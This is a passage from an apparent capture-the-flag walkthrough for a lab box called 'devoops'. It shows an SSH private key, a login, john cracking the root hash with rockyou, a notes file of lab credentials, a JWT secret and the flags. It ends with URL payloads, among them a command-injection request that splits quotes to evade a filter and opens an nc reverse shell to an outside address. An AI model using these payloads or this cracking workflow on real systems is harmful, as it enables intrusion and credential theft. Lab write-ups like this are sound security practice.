+b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
+QyNTUxOQAAACCMB5xEc6A2I69whyZDcTSPGVsz2jivuziHAEXaAlJLrgAAAJgA8k3lAPJN
+5QAAAAtzc2gtZWQyNTUxOQAAACCMB5xEc6A2I69whyZDcTSPGVsz2jivuziHAEXaAlJLrg
+AAAEBX7jUWSgQUQgA8z8yL85Eg1WiSgijSu3C4x8TVF/G3uIwHnERzoDYjr3CHJkNxNI8Z
+WzPaOK+7OIcARdoCUkuuAAAAEGhhbmFAZGV2b29wcy5obXYBAgMEBQ==
+-----END OPENSSH PRIVATE KEY-----

$ ssh-keygen -y -f id_rsa
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIwHnERzoDYjr3CHJkNxNI8ZWzPaOK+7OIcARdoCUkuu hana@devoops.hmv

$ ssh hana@192.168.0.104 -i id_rsa -p 2222
devoops:~$ id
uid=1001(hana) gid=100(users) groups=100(users),100(users)

devoops:~$ cat user.flag
flag{03d0e150ae9fc686a827b41e1969d497}

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
Using default input encoding: UTF-8
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Cost 1 (iteration count) is 5000 for all loaded hashes
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:02:16 11.67% (ETA: 03:04:04) 0g/s 13575p/s 13575c/s 13575C/s doverhigh..doom99
eris             (?)
1g 0:00:10:20 DONE (2025-07-17 02:55) 0.001610g/s 13331p/s 13331c/s 13331C/s erka_brilliant..erinemi1981Use the "--show" option to display all of the cracked passwords reliably
Session completed.

~ # cat N073.7X7
ssh://runner:Bo6xQ8Vrjm7rV1tii2gfRVW6T59jgGF7novHfQrkU3tzKmzVFxE7278L5raa2x9qCihrTrD6v0fu1m61ZkxJB5Gw@devoops.hmv
ssh://hana:UYi5Moj0BQw0QrGahe7i2Bs6VcyUcQMvmqDPs8aPdy8rJqBrcgPm33hbzBbY8j0og3aHN5bqAbKpze97BCLvuhgL@devoops.hmv
ssh://root:eris@devoops.hmv

gitea://hana:saki

jwt secret:
y0u_n3v3r_kn0w_1t -> BASE58 -> 2942szKG7Ev83aDviugAa6rF

user flag:
devoooooooops! -> MD5 -> flag{03d0e150ae9fc686a827b41e1969d497}

root flag:
Debug the world -> d36u9_th3_w0r1d! -> MD5 -> flag{a834296543f4c2990909ce1c56becfba}

~ # cat R007.7x7oOoOoOoOoOoO
flag{a834296543f4c2990909ce1c56becfba}
```

原页链接（显示文字与地址不同）

```text
file://$&')%7d/b|%5e$%7bforbidden.replace(/%5b.*+%3f%5e$%7b%7d()|%5b/%5d/%5d/g
http://$%7baddress%7d:$%7bport%7d%60
http://192.168.0.104:3000/execute?cmd=n%22%22c+192.168.0.169+1234+-e+s%22%22h
```
